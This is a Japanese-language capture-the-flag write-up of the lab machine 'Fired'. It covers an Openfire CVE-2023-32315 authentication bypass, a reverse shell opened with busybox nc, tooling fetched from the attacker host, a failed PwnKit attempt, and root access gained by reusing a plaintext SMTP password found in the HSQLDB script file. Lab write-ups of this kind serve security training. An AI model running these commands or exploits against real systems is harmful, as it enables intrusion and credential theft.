+++
title = "Proving Grounds Practice - Fired Writeup"
date = "2026-11-30"
description = "Openfire 4.7.3のCVE-2023-32315を利用して初期アクセスを取得し、組み込みデータベースに保存されたSMTPパスワードの再利用によってroot権限を取得"
tags = ["Proving Grounds Practice", "CTF", "[Linux]", "[Fired]", "[Openfire]", "[CVE-2023-32315]", "[PwnKit]", "[Credential Reuse]", "[Privilege Escalation]", "[easy]"]
categories = ["Proving Grounds Practice"]
toc = true
draft = false
+++

## Machine Info

| Field     | Details        |
| --------- | -------------- |
| Machine   | Fired          |
| OS        | Linux (Ubuntu) |
| Target IP | 192.168.186.96 |

---

## Reconnaissance

### Nmap Scan

まず、対象ホストに対して全TCPポートのスキャンを実施し、サービスとバージョンを確認する。

```bash
nmap -sV -sC -p- 192.168.186.96
```

スキャン結果から、以下のポートが開いていることを確認した。

```text
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
9090/tcp open  http     Jetty
9091/tcp open  ssl/http Jetty
```

ポート22ではOpenSSH、9090および9091ではJettyが稼働している。

特に、9090番ポートで稼働するWebサービスを調査することにした。

### Jetty Enumeration

Jettyに関連する既知の脆弱性を調査するため、SearchSploitを使用する。

```bash
searchsploit jetty
```

複数の脆弱性情報が見つかったが、今回のスキャン結果だけではJetty自体のバージョンを特定できなかった。

そこで、まずWebアプリケーションの内容を確認する。

```text
http://192.168.186.96:9090/login.jsp
```

ログイン画面から、対象ホストでは以下のアプリケーションが稼働していることが分かった。

```text
Openfire, Version: 4.7.3
```

Jetty単体ではなく、Webアプリケーションとして稼働しているOpenfireに着目して調査を進める。

---

## Enumeration

### Openfire Vulnerability Research

Openfire 4.7.3で利用できる既知の脆弱性を調査する。

```bash
searchsploit Openfire
```

SearchSploitでは古いバージョンを対象とした脆弱性情報が複数見つかった。

一方、Openfire 4.7.3に関連する脆弱性として、CVE-2023-32315が確認できた。

**CVE-2023-32315 - Openfire Authentication Bypass**

この脆弱性は、Openfireの管理コンソールにおける認証バイパスの脆弱性である。

関連するエクスプロイトを調査し、以下のGitHubリポジトリを参考にした。

- [CVE-2023-32315 - GitHub](https://github.com/miko550/CVE-2023-32315)

---

## Exploitation

### CVE-2023-32315 - Authentication Bypass

公開されているPythonスクリプトを使用して、対象のOpenfireに対する脆弱性の有無を確認する。

```bash
python3 a.py --url http://192.168.186.96:9090
```

実行結果は以下のとおり。

```text
[*] Launching exploit against: http://192.168.186.96:9090
[*] Checking if the target is vulnerable
[+] Target is vulnerable
[*] Adding credentials
[+] Successfully added, here are the credentials

[+] Username: hugme
[+] Password: HugmeNOW
```

対象ホストが脆弱であることが確認され、以下の認証情報が追加された。

| Field    | Value    |
| -------- | -------- |
| Username | hugme    |
| Password | HugmeNOW |

取得した認証情報を使用してOpenfireの管理画面にログインする。

認証後、管理画面へのアクセスが可能になった。

### Openfire Plugin Exploitation

管理画面にログインできたため、次にOpenfireのプラグイン機能に着目した。

Openfireの管理コンソールにはプラグインを管理する機能がある。

プラグイン機能を利用したコマンド実行やシェル取得の方法を調査し、以下のGitHubリポジトリを参考にした。

- [Openfire Plugin Exploit - GitHub](https://github.com/miko550/CVE-2023-32315)

攻撃者側でリバースシェルの接続を待ち受ける。

```bash
nc -lvnp 1234
```

対象ホストから攻撃者側に接続するため、取得したOpenfireの管理権限を利用して以下のコマンドを実行した。

```bash
busybox nc 192.168.45.183 1234 -e /bin/bash
```

接続が確立したため、現在のユーザーを確認する。

```bash
whoami
```

```text
openfire
```

Openfireの実行ユーザーとしてシェルを取得できた。

### Local Flag

初期アクセスに成功したため、ユーザーフラグを確認する。

```bash
cat local.txt
```

---

## Privilege Escalation

### Linux Enumeration - LinPEAS

初期アクセスで取得したシェルはroot権限ではなかったため、ローカル権限昇格の可能性を調査する。

まず、操作性を改善するためにPTYを取得する。

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

続いて、攻撃者側でHTTPサーバーを起動し、対象ホストにLinPEASを転送する。

攻撃者側：

```bash
python3 -m http.server 8000
```

対象ホスト：

```bash
wget http://192.168.45.183:8000/linpeas.sh
```

LinPEASを実行して、権限昇格につながる設定やファイルを調査する。

```bash
chmod +x linpeas.sh
./linpeas.sh
```

### Pkexec - PwnKit Investigation

LinPEASの結果から、pkexecに関する情報が見つかった。

```text
Checking Pkexec and Polkit

Pkexec binary found at: /bin/pkexec

Pkexec binary has SUID bit set!
-rwsr-xr-x 1 root root 31032 Feb 21 2022 /bin/pkexec

pkexec version 0.105

Potentially vulnerable to CVE-2021-4034 (PwnKit)
```

`/bin/pkexec` にSUIDビットが設定されており、root権限で実行されることが確認できた。

また、バージョンが0.105であったため、CVE-2021-4034（PwnKit）の影響を受ける可能性を考えた。

そこで、以下の公開リポジトリを参考にして調査した。

- [PwnKit - GitHub](https://github.com/ly4k/PwnKit)

対象ホストにPwnKitを転送して実行を試みた。

```bash
wget http://192.168.45.183:8000/PwnKit
```

しかし、今回の環境ではroot権限の取得には成功しなかった。

なお、pkexecの表示バージョンだけでは脆弱性の有無を確定できないため、ディストリビューションのパッケージバージョンやセキュリティパッチの適用状況を確認する必要がある。

### Writable Log Files

次に、LinPEASの結果から書き込み可能なログファイルを調査する。

```text
Checking Writable log files (logrotten)

logrotate 3.14.0

Default mail command: /usr/bin/mail
Default compress command: /bin/gzip
Default uncompress command: /bin/gunzip

Writable:
/var/log/openfire/openfire.log
/var/lib/openfire/embedded-db/openfire.log
```

Openfire関連のログファイルに書き込み権限があることが分かった。

また、logrotateのバージョンは3.14.0であった。

ログファイルへの書き込み権限は、logrotateの設定や実行条件によっては権限昇格につながる可能性がある。

ただし、今回はこの経路を利用せず、Openfireのデータベースを調査することにした。

### Openfire Database Enumeration

初期アクセスで取得したユーザーはOpenfireの実行ユーザーであるため、Openfire関連のディレクトリやファイルを調査する。

LinPEASで確認できた書き込み可能なログファイルの場所から、以下のディレクトリに着目した。

```bash
cd /var/lib/openfire/embedded-db/
ls -la
```

実行結果：

```text
openfire.lck
openfire.log
openfire.properties
openfire.script
openfire.tmp
```

このディレクトリには、Openfireが利用する組み込みデータベースのファイルが存在していた。

HSQLDBでは、`.script` ファイルにSQL文形式でデータベースの内容が保存される。

そのため、アプリケーションの設定情報や認証情報が含まれていないか調査する。

```bash
cat openfire.script
```

ファイルの内容から、以下のSQL文を発見した。

```sql
INSERT INTO OFPROPERTY VALUES('mail.smtp.password','OpenFireAtEveryone',0,NULL)
```

`mail.smtp.password` というプロパティにSMTPのパスワードが保存されていることが分かった。

取得したパスワードは以下のとおり。

```text
OpenFireAtEveryone
```

### Root Password Reuse

取得したSMTPパスワードが、Linuxのrootアカウントでも利用できる可能性を考えた。

そこで、取得したパスワードを使用してrootへの切り替えを試みる。

```bash
su root
```

パスワード入力：

```text
OpenFireAtEveryone
```

実行後、rootへの切り替えに成功した。

```bash
whoami
```

```text
root
```

これにより、root権限の取得に成功した。

---

## Root Flag

最後にrootのホームディレクトリに移動し、proof.txtを確認する。

```bash
cd /root
cat proof.txt
```

root権限でのコマンド実行を確認できた。

---

## Summary

今回のFiredでは、Openfire 4.7.3に存在するCVE-2023-32315を利用して管理コンソールへの認証を回避し、プラグイン機能を利用して初期アクセスを取得した。

初期アクセス後はLinPEASを使用してローカル環境を調査した。

pkexecにSUIDビットが設定されていたためPwnKitを試したが、root権限の取得には至らなかった。

その後、Openfireのデータベースファイルである `openfire.script` を調査したところ、SMTPパスワードが平文で保存されていることを発見した。

取得したパスワードをrootアカウントに対して使用した結果、パスワードの再利用が確認でき、最終的にroot権限を取得した。

攻略の流れは以下のとおり。

1. Nmapによるポート・サービスの列挙
2. Openfire 4.7.3の特定
3. CVE-2023-32315による認証バイパス
4. Openfire管理コンソールへのログイン
5. プラグイン機能を利用したリバースシェルの取得
6. LinPEASによるローカル環境の列挙
7. PwnKitの調査（失敗）
8. Openfireの組み込みデータベースの調査
9. `openfire.script` からSMTPパスワードを発見
10. パスワードの再利用によるroot権限の取得

今回のポイントは、**アプリケーションのデータベースに保存された認証情報が、Linuxのrootアカウントにも再利用されていたこと**である。
